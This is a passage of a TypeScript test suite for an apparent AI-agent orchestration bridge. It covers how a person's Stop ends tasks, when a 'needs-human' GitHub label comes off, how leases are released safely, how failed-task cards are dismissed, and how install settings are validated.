        expect.objectContaining({ action: 'task.stopped', payload: expect.objectContaining({ afterAnswer: expect.objectContaining({ needsHuman: true }) }) }),
      );
    });

    it('stays when another question waits on the subject', async () => {
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([
        { id: 'gate-0', taskId: 'task-81', addedNeedsHuman: true },
        { id: 'gate-other', taskId: 'task-90', addedNeedsHuman: false },
      ] as never);
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('stays when a person put it there before the question was asked', async () => {
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([{ id: 'gate-0', taskId: 'task-81', addedNeedsHuman: false }] as never);
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('stays on an issue labelled openadlc:ignore, which the crew leaves alone', async () => {
      labels = ['needs-human', 'openadlc:ignore'];
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([{ id: 'gate-0', taskId: 'task-81', addedNeedsHuman: true }] as never);
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('does not undo the stop when GitHub refuses, and says so in the thread', async () => {
      removeLabel.mockRejectedValueOnce(new Error('GitHub 502') as never);
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([{ id: 'gate-0', taskId: 'task-81', addedNeedsHuman: true }] as never);
      const response = await stop();
      expect(response.status).toBe(200);
      expect(await response.json()).toMatchObject({ questionsClosed: 1, stopped: true });
      expect(said()).toContainEqual(expect.objectContaining({ kind: 'sys', text: expect.stringContaining('needs-human is still on openadlc#81'), note: 'GitHub 502' }));
    });
  });

  /**
   * A `needs-human` no question recorded as its own: a bot put it on itself,
   * and the question it asked after found it on. On 2026-10-22 a person's Stop
   * on #74's intake closed its question and left the label on: the dispatcher
   * would not lease the issue again, and no card said why. GitHub's timeline
   * says who put it on and when.
   */
  describe('needs-human the task’s own account put on while it ran', () => {
    const BOT_LOGIN = 'openadlc-atlas-janedoe';
    let labels: string[];
    let labelled: { actor: { login: string } | null; createdAt: string; label: { name: string } }[];
    const removeLabel = vi.fn(async () => undefined);
    const request = vi.fn(async (_method: string, _path: string, _body?: unknown): Promise<unknown> => ({
      data: { repository: { issueOrPullRequest: { timelineItems: { nodes: labelled } } } },
    }));
    const by = (login: string, createdAt: string, name = 'needs-human', databaseId?: number) => ({
      actor: { login, ...(databaseId !== undefined ? { databaseId } : {}) },
      createdAt,
      label: { name },
    });
    const getIssue = vi.fn(async (_repo: string, _number: number, _options?: unknown) => ({ labels }));

    beforeEach(() => {
      task = { ...FAILED, state: 'paused', createdAt: '2026-10-22T16:32:00.000Z', startedAt: '2026-10-22T16:32:52.000Z' };
      openGates = [{ taskId: 'task-81' }];
      labels = ['needs-human', 'adlc:intake', 'do:ai'];
      labelled = [by('janedoe-openadlc-flow', '2026-10-22T16:32:51Z', 'adlc:intake'), by(BOT_LOGIN, '2026-10-22T16:33:55Z')];
      removeLabel.mockClear();
      request.mockClear();
      vi.mocked(repos.listRepos).mockImplementation((async () => [{ id: 'repo-openadlc', name: 'openadlc', fullName: 'janedoe/openadlc' }]) as never);
      vi.mocked(bots.getBotById).mockImplementation(async () => ({ id: 'bot-intake', name: 'intake', role: 'intake', githubLogin: BOT_LOGIN }) as never);
      vi.mocked(bots.listBots).mockImplementation(async () =>
        [
          { id: 'bot-flow', name: 'janedoe-openadlc-flow', role: 'automation', githubLogin: 'janedoe-openadlc-flow' },
          { id: 'bot-intake', name: 'intake', role: 'intake', githubLogin: BOT_LOGIN },
        ] as never,
      );
      // The label was on when the question was asked, so the question did not
      // record it as its own.
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([{ id: 'gate-0', taskId: 'task-81', addedNeedsHuman: false }] as never);
      vi.mocked(threads.listGatesForTasks).mockResolvedValue([{ id: 'gate-0', taskId: 'task-81', addedNeedsHuman: false }] as never);
      asBot.mockReset().mockImplementation(async () => ({ getIssue, removeLabel, request }));
      getIssue.mockClear();
    });

    afterEach(() => {
      vi.mocked(bots.listBots).mockImplementation(async () => DEFAULT_CREW as never);
      vi.mocked(threads.listGatesForTasks).mockResolvedValue([] as never);
      delete (credentials as Record<string, unknown>).getCredential;
    });

    it('comes off when the newest labelling is the task’s own account’s, since the task started', async () => {
      expect((await stop()).status).toBe(200);
      // Each of the Stop's GitHub calls is bounded, after the answer too: a
      // shutdown waits only ten seconds for what is left.
      expect(getIssue).toHaveBeenCalledWith('janedoe/openadlc', 81, { timeoutMs: 5_000 });
      expect(request).toHaveBeenCalledWith(
        'POST',
        '/graphql',
        expect.objectContaining({ variables: { owner: 'janedoe', name: 'openadlc', number: 81 } }),
        { timeoutMs: 5_000 },
      );
      expect(removeLabel).toHaveBeenCalledWith('janedoe/openadlc', 81, 'needs-human', { timeoutMs: 5_000 });
      // Audited before the answer, which leaves GitHub's timeline to after it.
      expect(vi.mocked(audit)).toHaveBeenCalledWith(
        expect.objectContaining({ action: 'task.stopped', payload: expect.objectContaining({ afterAnswer: expect.objectContaining({ needsHuman: true }) }) }),
      );
    });

    it('comes off a task that asked nothing, which put it on itself and failed', async () => {
      task = { ...FAILED, createdAt: '2026-10-22T16:32:00.000Z', startedAt: '2026-10-22T16:32:52.000Z' };
      openGates = [];
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([] as never);
      expect((await stop()).status).toBe(200);
      expect(removeLabel).toHaveBeenCalledWith('janedoe/openadlc', 81, 'needs-human', { timeoutMs: 5_000 });
    });

    it('stays when a person put it on last', async () => {
      labelled = [by(BOT_LOGIN, '2026-10-22T16:33:55Z'), by('janedoe', '2026-10-22T16:40:00Z')];
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('stays when another crew account put it on, as the automation account does to hold work for a person', async () => {
      // "Hold this PR", a send-back past its limit, an unreviewed merge: each
      // labels as the automation account, on purpose.
      labelled = [by('janedoe-openadlc-flow', '2026-10-22T16:40:00Z')];
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('stays when the task’s account is the automation account’s too, whose labels hold work on purpose', async () => {
      // The fixture's logins must be one account for this to mean anything.
      vi.mocked(bots.getBotById).mockImplementation(async () => ({ id: 'bot-intake', name: 'intake', role: 'intake', githubLogin: 'janedoe-openadlc-flow' }) as never);
      vi.mocked(bots.listBots).mockImplementation(async () =>
        [
          { id: 'bot-flow', name: 'janedoe-openadlc-flow', role: 'automation', githubLogin: 'janedoe-openadlc-flow' },
          { id: 'bot-intake', name: 'intake', role: 'intake', githubLogin: 'janedoe-openadlc-flow' },
        ] as never,
      );
      labelled = [by('janedoe-openadlc-flow', '2026-10-22T16:40:00Z')];
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('compares accounts by the id GitHub gives, so a renamed account is still the task’s and a reused login is not', async () => {
      Object.assign(credentials, {
        getCredential: vi.fn(async (botId: string) => ({ githubUserId: botId === 'bot-intake' ? 501 : 900 })),
      });
      labelled = [by('openadlc-atlas-renamed', '2026-10-22T16:33:55Z', 'needs-human', 501)];
      expect((await stop()).status).toBe(200);
      expect(removeLabel).toHaveBeenCalledTimes(1);

      removeLabel.mockClear();
      task = { ...FAILED, state: 'paused', createdAt: '2026-10-22T16:32:00.000Z', startedAt: '2026-10-22T16:32:52.000Z' };
      labelled = [by(BOT_LOGIN, '2026-10-22T16:33:55Z', 'needs-human', 777)];
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it.each([
      ['a refused plan change', 'plan change refused by janedoe'],
      ['a hand-off at the cost cap', 'stopped at the cost cap: hand it to a person (janedoe)'],
    ])('stays on a task %s ended, which kept the label so the issue is not leased again', async (_what, exitReason) => {
      // The thread still offers Stop on it, and the timeline names the task's
      // own account: the question that put the label on was answered.
      task = { ...FAILED, state: 'stopped', exitReason, createdAt: '2026-10-22T16:32:00.000Z', startedAt: '2026-10-22T16:32:52.000Z' };
      openGates = [];
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([] as never);
      vi.mocked(threads.listGatesForTasks).mockResolvedValue([] as never);
      expect((await stop()).status).toBe(200);
      expect(request).not.toHaveBeenCalled();
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('stays when a question the task asked, answered since, recorded putting it on: that question’s rule decides', async () => {
      openGates = [];
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([] as never);
      vi.mocked(threads.listGatesForTasks).mockResolvedValue([{ id: 'gate-old', taskId: 'task-81', state: 'answered', addedNeedsHuman: true }] as never);
      expect((await stop()).status).toBe(200);
      expect(request).not.toHaveBeenCalled();
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('stays when it was put on before the task started', async () => {
      labelled = [by(BOT_LOGIN, '2026-10-22T16:00:00Z')];
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it.each(['do:legal', 'do:human', 'do:product'])('stays on a %s issue, which triage gives it on purpose because a person owes the work', async (owed) => {
      labels = ['needs-human', owed];
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('stays when another question still waits on the subject', async () => {
      vi.mocked(threads.listOpenGatesOnSubject).mockResolvedValue([
        { id: 'gate-0', taskId: 'task-81', addedNeedsHuman: false },
        { id: 'gate-other', taskId: 'task-90', addedNeedsHuman: true },
      ] as never);
      expect((await stop()).status).toBe(200);
      expect(removeLabel).not.toHaveBeenCalled();
    });

    it('stays, and the stop stands, when GitHub’s timeline cannot be read', async () => {
      request.mockRejectedValueOnce(new Error('GitHub 502'));
      const response = await stop();
      expect(response.status).toBe(200);
      expect(await response.json()).toMatchObject({ stopped: true });
      expect(removeLabel).not.toHaveBeenCalled();
    });
  });

  it.each(['questions', 'draft'])('abandons a console request in %s whose triage a person stopped, which was left hidden and never ended', async (state) => {
    // Stop on a request's question card ended the task and left the request in
    // `questions`: off the board, out of Needs you, and never started again.
    stored.requests = [{ id: 'a4b02784-0000-0000-0000-000000000000', state, createdAt: '2026-10-22T00:00:00.000Z' }];
    task = { ...FAILED, state: 'paused', subjectRef: 'request:a4b02784', leaseId: null };
    openGates = [{ taskId: 'task-81' }];
    const response = await stop();
    expect(response.status).toBe(200);
    expect(await response.json()).toMatchObject({ questionsClosed: 1, stopped: true });
    expect(stored.requests[0]!.state).toBe('abandoned');
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'task.stopped', payload: expect.objectContaining({ requestAbandoned: true }) }),
    );
  });

  it('leaves a request alone when the stop is for unfinished work, which abandonRequest moves itself', async () => {
    stored.requests = [{ id: 'a4b02784-0000-0000-0000-000000000000', state: 'questions', createdAt: '2026-10-22T00:00:00.000Z' }];
    task = { ...FAILED, state: 'paused', subjectRef: 'request:a4b02784', leaseId: null };
    const { stopTask } = await import('./api.js');
    const result = await stopTask('task-81', 'bridge', 'its issue merged', { cancelTask: async () => undefined } as never, { unfinished: true });
    expect(result.stopped).toBe(true);
    expect(stored.requests[0]!.state).toBe('questions');
  });

  it('leaves an issue alone, which has no request to move', async () => {
    task = { ...FAILED, state: 'paused' };
    vi.mocked(requests.updateRequest).mockClear();
    const response = await stop();
    expect(response.status).toBe(200);
    expect(vi.mocked(requests.updateRequest)).not.toHaveBeenCalled();
  });

  it('is stopped all the same when hostd refuses after the answer, keeps the lease, and says so in the thread', async () => {
    hostdStatus = 500;
    const response = await stop();
    expect(response.status).toBe(200);
    expect(await response.json()).toMatchObject({ state: 'stopped', stopped: true });
    expect(asked).toEqual([{ method: 'POST', url: '/tasks/task-81/cancel', secret: 'install-secret-for-the-test' }]);
    // hostd keeps what was not pushed as it ends the session; a build leased
    // the issue before that would start without it.
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).not.toHaveBeenCalled();
    expect(said()).toContainEqual(
      expect.objectContaining({
        kind: 'sys',
        // An in-task lease is the idle-lease check's; a paused one is not.
        text: expect.stringMatching(/hostd did not end its session, so its lease is kept.*A Stop sent again asks hostd again.*idle-lease check lets it go about 15 minutes after the stop/),
      }),
    );
  });

  it('says a paused lease it kept is the reconciler’s, and one with a pull request stays while that is open', async () => {
    hostdStatus = 500;
    task = { ...FAILED, state: 'paused' };
    lease = { id: 'lease-81', state: 'paused', botId: 'bot-intake' };
    await stop();
    expect(said()).toContainEqual(expect.objectContaining({ text: expect.stringContaining('the reconciler lets it go on its next pass') }));

    vi.mocked(threads.addMessage).mockClear();
    lease = { id: 'lease-81', state: 'in_task', botId: 'bot-intake', prNumber: 95 } as never;
    task = { ...FAILED };
    await stop();
    expect(said()).toContainEqual(expect.objectContaining({ text: expect.stringContaining('it stays while pull request #95 is open') }));
  });

  it('asks hostd again on a second Stop when the first cancel was not taken, and lets the lease go then', async () => {
    hostdStatus = 500;
    expect(await (await stop()).json()).toMatchObject({ stopped: true });
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).not.toHaveBeenCalled();
    // As the database has it now: stopped, by this person.
    task = { ...FAILED, state: 'stopped', exitReason: String(vi.mocked(audit).mock.calls[0]![0].payload?.reason) };

    hostdStatus = 200;
    const again = await stop();

    expect(await again.json()).toMatchObject({ state: 'stopped', stopped: true, releasedLease: null });
    expect(asked).toHaveLength(2);
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).toHaveBeenCalledWith('lease-81');
    // Stopped once: the second press is not audited as another stop.
    expect(vi.mocked(audit).mock.calls.filter(([entry]) => entry.action === 'task.stopped')).toHaveLength(1);

    // Done now: a third press changes nothing.
    expect(await (await stop()).json()).toMatchObject({ stopped: false });
    expect(asked).toHaveLength(2);
  });

  it('does not let go of a lease a Try again took up between the answer and the release', async () => {
    // Stop let the lease go by id once hostd had ended the session, seconds
    // after its checks; a Try again in between reused the lease, and the
    // release freed it under the new build.
    task = { ...FAILED, kind: 'implement' };
    active = { id: 'lease-81', state: 'in_task', botId: 'bot-intake' };
    const working: { id: string; leaseId: string; state: string }[] = [];
    // As the guarded statement does: refused while a task works under the lease.
    vi.mocked(leases.releaseUnlessWorkedUnder).mockImplementation(async (id: string) => !working.some((one) => one.leaseId === id));
    const { startBuild } = await import('./build-start.js');
    vi.mocked(startBuild).mockImplementationOnce(async (_deps, input) => {
      working.push({ id: 'task-2', leaseId: input.leaseId, state: 'queued' });
      return { taskId: 'task-2', session: 's' };
    });
    let release: () => void = () => undefined;
    const cancelling = { cancelTask: vi.fn(() => new Promise<void>((resolve) => (release = resolve))) };
    const { stopTask } = await import('./api.js');

    expect(await stopTask('task-81', 'janedoe', '', cancelling, { afterwards })).toMatchObject({ stopped: true });
    const retried = await fetch(`${bridgeUrl}/v1/tasks/task-81/retry`, { method: 'POST' });
    expect(retried.status).toBe(200);
    expect(working).toEqual([{ id: 'task-2', leaseId: 'lease-81', state: 'queued' }]);

    release();
    await afterwards.settled();

    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).toHaveBeenCalledWith('lease-81');
    expect(vi.mocked(leases.setLeaseState)).not.toHaveBeenCalledWith('lease-81', 'released');
    expect(vi.mocked(audit)).not.toHaveBeenCalledWith(expect.objectContaining({ action: 'lease.released' }));
  });

  it('answers before hostd has ended its session, which follows', async () => {
    // Stop waited for hostd's cancel and GitHub's label before it answered.
    let release: () => void = () => undefined;
    const cancelling = { cancelTask: vi.fn(() => new Promise<void>((resolve) => (release = resolve))) };
    const { stopTask } = await import('./api.js');
    const answered = await stopTask('task-81', 'janedoe', '', cancelling, { afterwards });

    expect(answered).toMatchObject({ state: 'stopped', releasedLease: null, stopped: true });
    expect(vi.mocked(tasks.updateTaskState)).toHaveBeenCalledWith('task-81', 'stopped', expect.anything());
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'task.stopped' }));
    await new Promise((resolve) => setImmediate(resolve));
    expect(cancelling.cancelTask).toHaveBeenCalledTimes(1);
    // The lease goes once hostd has kept the branch and given the computer back.
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).not.toHaveBeenCalled();

    release();
    await afterwards.settled();
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).toHaveBeenCalledWith('lease-81');
  });

  it('does nothing again when pressed twice: a task a person stopped is not stopped again', async () => {
    expect((await stop()).status).toBe(200);
    task = { ...FAILED, state: 'stopped', exitReason: String(vi.mocked(audit).mock.calls[0]![0].payload?.reason) };

    const again = await stop();

    expect(again.status).toBe(200);
    expect(await again.json()).toMatchObject({ state: 'stopped', stopped: false, releasedLease: null });
    expect(asked).toHaveLength(1);
    expect(vi.mocked(audit).mock.calls.filter(([entry]) => entry.action === 'task.stopped')).toHaveLength(1);
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).toHaveBeenCalledTimes(1);
  });

  it('stops a task paused on nothing a person is asked', async () => {
    task = { ...FAILED, state: 'paused' };
    const response = await stop();
    expect(response.status).toBe(200);
    expect(await response.json()).toMatchObject({ questionsClosed: 0, stopped: true });
    expect(asked).toHaveLength(1);
  });

  it('refuses when the same work is going again, from a stale card', async () => {
    // Try again reuses the lease; stopping the old task must not pull it from under the new one.
    onSubject = [{ ...FAILED, id: 'task-82', state: 'running' }];
    const response = await stop();
    expect(response.status).toBe(409);
    expect(((await response.json()) as { error: string }).error).toContain('going again');
    expect(asked).toEqual([]);
    expect(vi.mocked(leases.setLeaseState)).not.toHaveBeenCalled();
  });

  it('releases the lease its bot holds on the issue, for a build that recorded none', async () => {
    task = { ...FAILED, kind: 'implement', subjectRef: 'openadlc#81', leaseId: null };
    lease = null;
    active = { id: 'lease-build', state: 'in_task', botId: 'bot-intake' };
    const response = await stop();
    expect(await response.json()).toMatchObject({ stopped: true });
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).toHaveBeenCalledWith('lease-build');
  });

  it('leaves a lease another unfinished task on the subject works under', async () => {
    // Its bot was leased the issue again, and is building under the same lease.
    task = { ...FAILED, kind: 'implement', leaseId: null };
    lease = null;
    active = { id: 'lease-build', state: 'in_task', botId: 'bot-intake' };
    onSubject = [{ ...FAILED, id: 'task-83', kind: 'patch', state: 'running', leaseId: 'lease-build' }];
    const response = await stop();
    expect(response.status).toBe(200);
    expect(await response.json()).toMatchObject({ releasedLease: null });
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).not.toHaveBeenCalled();
  });

  it('leaves a lease a task on another subject works under, such as a patch on the pull request', async () => {
    elsewhere = [{ ...FAILED, id: 'task-patch', kind: 'patch', subjectRef: 'openadlc#95', state: 'running', botId: 'bot-builder', leaseId: 'lease-81' }];
    const response = await stop();
    expect(response.status).toBe(200);
    expect(await response.json()).toMatchObject({ releasedLease: null });
    expect(vi.mocked(leases.releaseUnlessWorkedUnder)).not.toHaveBeenCalled();
  });

  it('audits the stop, and says so in the thread, when the lease cannot be let go after the answer', async () => {
    vi.mocked(leases.releaseUnlessWorkedUnder).mockRejectedValueOnce(new Error('connection reset'));
    const response = await stop();
    expect(response.status).toBe(200);
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'task.stopped', payload: expect.objectContaining({ afterAnswer: expect.objectContaining({ lease: 'lease-81' }) }) }),
    );
    expect(vi.mocked(audit)).not.toHaveBeenCalledWith(expect.objectContaining({ action: 'lease.released' }));
    expect(said()).toContainEqual(
      expect.objectContaining({ kind: 'sys', text: expect.stringContaining('its lease could not be let go; otherwise the idle-lease check lets it go'), note: 'connection reset' }),
    );
  });

  it('says it is stopped, and that its lease was not looked at, when the lease cannot be read', async () => {
    vi.mocked(leases.getLease).mockRejectedValueOnce(new Error('connection reset'));
    const response = await stop();
    expect(response.status).toBe(500);
    expect(((await response.json()) as { error: string }).error).toContain('it is stopped, but its lease could not be released');
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'task.stopped', payload: expect.objectContaining({ lease: null, leaseError: 'connection reset' }) }),
    );
  });

  describe('when its repository is removed from OpenADLC', () => {
    const cancelled: { id: string; reason: string }[] = [];
    const cancelling = { cancelTask: vi.fn(async (id: string, reason: string) => void cancelled.push({ id, reason })) };
    const removing = async (id = 'task-81') => {
      const { stopTask } = await import('./api.js');
      return stopTask(id, 'janedoe', 'repository removed from OpenADLC by janedoe', cancelling, { unfinished: true });
    };

    beforeEach(() => {
      cancelled.length = 0;
      vi.mocked(threads.expireGatesOfTask).mockImplementation(async () => ['gate-9'] as never);
    });

    it('stops one paused on a question, and closes the question so it leaves Needs you', async () => {
      task = { ...FAILED, state: 'paused' };
      openGates = [{ taskId: 'task-81' }];

      expect(await removing()).toEqual({ task: 'task-81', state: 'stopped', releasedLease: 'lease-81', questionsClosed: 1, stopped: true });
      // Guarded, as the console's is: a task started under it since is not left without it.
      expect(vi.mocked(leases.releaseUnlessWorkedUnder)).toHaveBeenCalledWith('lease-81');
      expect(cancelled).toEqual([{ id: 'task-81', reason: 'stopped by a person from the console (janedoe): repository removed from OpenADLC by janedoe' }]);
      expect(threads.expireGatesOfTask).toHaveBeenCalledWith('task-81', 'janedoe', 'repository removed from OpenADLC by janedoe');
      expect(vi.mocked(audit)).toHaveBeenCalledWith(
        expect.objectContaining({
          action: 'task.stopped',
          target: 'openadlc#81',
          payload: expect.objectContaining({ was: 'paused', questionsClosed: 1, reason: expect.stringContaining('repository removed from OpenADLC by janedoe') }),
        }),
      );
    });

    it('stops one running or queued, which a card’s Stop refuses', async () => {
      for (const state of ['running', 'queued']) {
        task = { ...FAILED, state };
        expect(await removing()).toMatchObject({ state: 'stopped' });
      }
      expect(cancelled).toHaveLength(2);
    });

    it('stops it even with the same work going again, since that task is stopped too', async () => {
      task = { ...FAILED, state: 'running' };
      onSubject = [{ ...FAILED, id: 'task-82', state: 'running' }];
      expect(await removing()).toMatchObject({ state: 'stopped' });
    });

    it('leaves a task that ended on its own as it ended, without asking hostd', async () => {
      task = { ...FAILED, state: 'done' };
      // `stopped: false`, so a close that says what it stopped says nothing of it.
      expect(await removing()).toEqual({ task: 'task-81', state: 'done', releasedLease: null, questionsClosed: 0, stopped: false });
      expect(cancelled).toEqual([]);
      expect(vi.mocked(audit)).not.toHaveBeenCalled();
    });

    it('says a stop the bridge made is the bridge’s, with why, and not a person’s', async () => {
      // A review its pull request's merge stopped (`Webhooks.stopReviewsOf`)
      // was recorded "stopped by a person from the console (bridge): its pull
      // request merged", and the crew page counted it as a person's stop.
      task = { ...FAILED, state: 'running' };
      const { stopTask } = await import('./api.js');
      expect(await stopTask('task-81', 'bridge', 'its pull request merged', cancelling, { unfinished: true })).toMatchObject({ state: 'stopped', stopped: true });
      expect(cancelled).toEqual([{ id: 'task-81', reason: 'stopped by the bridge: its pull request merged' }]);
      expect(vi.mocked(audit)).toHaveBeenCalledWith(
        expect.objectContaining({ actor: 'bridge', action: 'task.stopped', payload: expect.objectContaining({ reason: 'stopped by the bridge: its pull request merged' }) }),
      );
      const { STOPPED_BY_A_PERSON } = await import('./attention.js');
      const { stoppedByTheBridge } = await import('./bridge-stops.js');
      expect(cancelled[0]!.reason.startsWith(STOPPED_BY_A_PERSON)).toBe(false);
      expect(stoppedByTheBridge({ state: 'stopped', exitReason: cancelled[0]!.reason })).toBe(true);
    });

    it('says so when hostd does not stop it, and closes nothing', async () => {
      task = { ...FAILED, state: 'paused' };
      cancelling.cancelTask.mockRejectedValueOnce(new Error('connect ECONNREFUSED'));
      await expect(removing()).rejects.toThrow('hostd did not stop it: connect ECONNREFUSED');
      expect(threads.expireGatesOfTask).not.toHaveBeenCalled();
    });

    it('does not fail for a lease or a question it could not let go: the removal goes on to those', async () => {
      task = { ...FAILED, state: 'running' };
      vi.mocked(leases.releaseUnlessWorkedUnder).mockRejectedValueOnce(new Error('connection reset'));
      vi.mocked(threads.expireGatesOfTask).mockRejectedValueOnce(new Error('connection reset'));
      expect(await removing()).toMatchObject({ state: 'stopped', releasedLease: null, questionsClosed: 0 });
      expect(vi.mocked(audit)).toHaveBeenCalledWith(
        expect.objectContaining({ payload: expect.objectContaining({ leaseError: 'connection reset', questionError: 'connection reset' }) }),
      );
    });
  });

  it('does not stop a task that an answer resumed since the card was drawn', async () => {
    task = { ...FAILED, state: 'paused' };
    let reads = 0;
    vi.mocked(tasks.getTask).mockImplementation(async () => (++reads === 1 ? task : { ...FAILED, state: 'running' }) as never);
    const response = await stop();
    expect(response.status).toBe(409);
    expect(asked).toEqual([]);
  });
});

describe('dismissing a failed task’s card', () => {
  let task: Record<string, unknown> | null;

  beforeEach(() => {
    task = { id: 'task-81', botId: 'bot-intake', kind: 'review', state: 'failed', subjectRef: 'openadlc#81', endedAt: '2026-09-30T00:44:00.000Z' };
    vi.mocked(tasks.getTask).mockImplementation(async () => task as never);
    vi.mocked(audit).mockClear();
    vi.mocked(acknowledgements.acknowledge).mockClear();
  });

  const dismiss = (body: Record<string, unknown>) =>
    fetch(`${bridgeUrl}/v1/tasks/task-81/dismiss`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });

  it('keeps the ending the card showed, audits who dismissed which task, and stops nothing', async () => {
    const response = await dismiss({ occurrence: '2026-09-30T00:44:00.000Z' });

    expect(response.status).toBe(200);
    expect(await response.json()).toEqual({ task: 'task-81', dismissed: '2026-09-30T00:44:00.000Z' });
    expect(acknowledgements.acknowledge).toHaveBeenCalledWith('task:task-81', '2026-09-30T00:44:00.000Z', expect.any(String));
    expect(audit).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'task.dismissed', target: 'openadlc#81', payload: expect.objectContaining({ task: 'task-81', occurrence: '2026-09-30T00:44:00.000Z' }) }),
    );
    // Not hostd's: nothing is cancelled or run again.
    expect(asked).toEqual([]);
  });

  it('forgets task dismissals older than the week a failure is read for', async () => {
    vi.mocked(acknowledgements.forgetBefore).mockClear();
    const before = Date.now();
    await dismiss({});
    const [prefix, cutoff] = vi.mocked(acknowledgements.forgetBefore).mock.calls[0]!;
    expect(prefix).toBe('task:');
    expect(before - cutoff.getTime()).toBeGreaterThanOrEqual(7 * 24 * 60 * 60 * 1000 - 1000);
    expect(before - cutoff.getTime()).toBeLessThanOrEqual(7 * 24 * 60 * 60 * 1000 + 1000);
  });

  it('is dismissed even when old dismissals cannot be forgotten', async () => {
    vi.mocked(acknowledgements.forgetBefore).mockRejectedValueOnce(new Error('database gone'));
    expect((await dismiss({})).status).toBe(200);
  });

  it('takes the task’s own ending when the card sent none', async () => {
    await dismiss({});
    expect(acknowledgements.acknowledge).toHaveBeenCalledWith('task:task-81', '2026-09-30T00:44:00.000Z', expect.any(String));
  });

  it('is refused for a task that is still going, or is not there', async () => {
    task = { ...task, state: 'running' };
    expect((await dismiss({})).status).toBe(409);
    task = null;
    expect((await dismiss({})).status).toBe(404);
    expect(acknowledgements.acknowledge).not.toHaveBeenCalled();
  });
});

describe('the install’s people, written through PATCH /v1/install', () => {
  it('refuses an entry that is not a GitHub login, before it reaches AGENTS.md or CODEOWNERS', async () => {
    for (const humans of ['janedoe, jane doe', '@janedoe', 'janedoe;bob']) {
      const response = await fetch(`${bridgeUrl}/v1/install`, {
        method: 'PATCH',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ humans }),
      });
      expect(response.status, humans).toBe(400);
      expect(((await response.json()) as { error: string }).error).toContain('is not a GitHub username');
    }
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });

  it('refuses the accounts they are pinned to, which only the bridge writes, from GitHub’s answer', async () => {
    const response = await fetch(`${bridgeUrl}/v1/install`, {
      method: 'PATCH',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ humanIds: JSON.stringify({ janedoe: 999 }) }),
    });
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toContain('kept by the bridge');
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalled();
  });
});

describe('keeping the host awake, through GET and PATCH /v1/install', () => {
  const evaluateSoon = vi.fn();
  let holding = false;
  let available = true;

  beforeEach(() => {
    evaluateSoon.mockClear();
    vi.mocked(audit).mockClear();
    holding = false;
    available = true;
    apiDeps.keepAwake = { state: () => ({ available, holding }), evaluateSoon };
    // The fields the install's answer reads, which this file's bridge has none of.
    Object.assign(apiDeps.config, { organization: 'exampleco', webhookSecret: '', gitHubClientId: '', automationBot: null, humans: [], publicUrl: '', operatorEmail: '' });
  });

  const patch = (body: Record<string, unknown>) =>
    fetch(`${bridgeUrl}/v1/install`, { method: 'PATCH', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
  const read = async () => {
    const body = (await (await fetch(`${bridgeUrl}/v1/install`)).json()) as { keepAwake?: unknown; error?: string };
    if (body.error) throw new Error(body.error);
    return body.keepAwake;
  };

  it('says whether it can hold, whether the switch is on, and whether it holds now', async () => {
    expect(await read()).toEqual({ available: true, on: true, holding: false });
    holding = true;
    stored.settings = { keepAwake: 'on' };
    expect(await read()).toEqual({ available: true, on: true, holding: true });
    stored.settings = { keepAwake: 'off' };
    holding = false;
    available = false;
    expect(await read()).toEqual({ available: false, on: false, holding: false });
  });

  it('says nothing of it on a bridge that does not keep its host awake', async () => {
    delete apiDeps.keepAwake;
    expect(await read()).toBeUndefined();
  });

  it('is switched off and on, audited by name, and looked at again at once', async () => {
    expect((await patch({ keepAwake: 'off' })).status).toBe(200);
    expect(stored.settings.keepAwake).toBe('off');
    expect(evaluateSoon).toHaveBeenCalledTimes(1);
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'install.configured', payload: { keys: ['keepAwake'] } }));

    expect((await patch({ keepAwake: 'on' })).status).toBe(200);
    expect(stored.settings.keepAwake).toBe('on');
    expect(evaluateSoon).toHaveBeenCalledTimes(2);
  });

  it('refuses anything but on or off, and writes nothing else in the request', async () => {
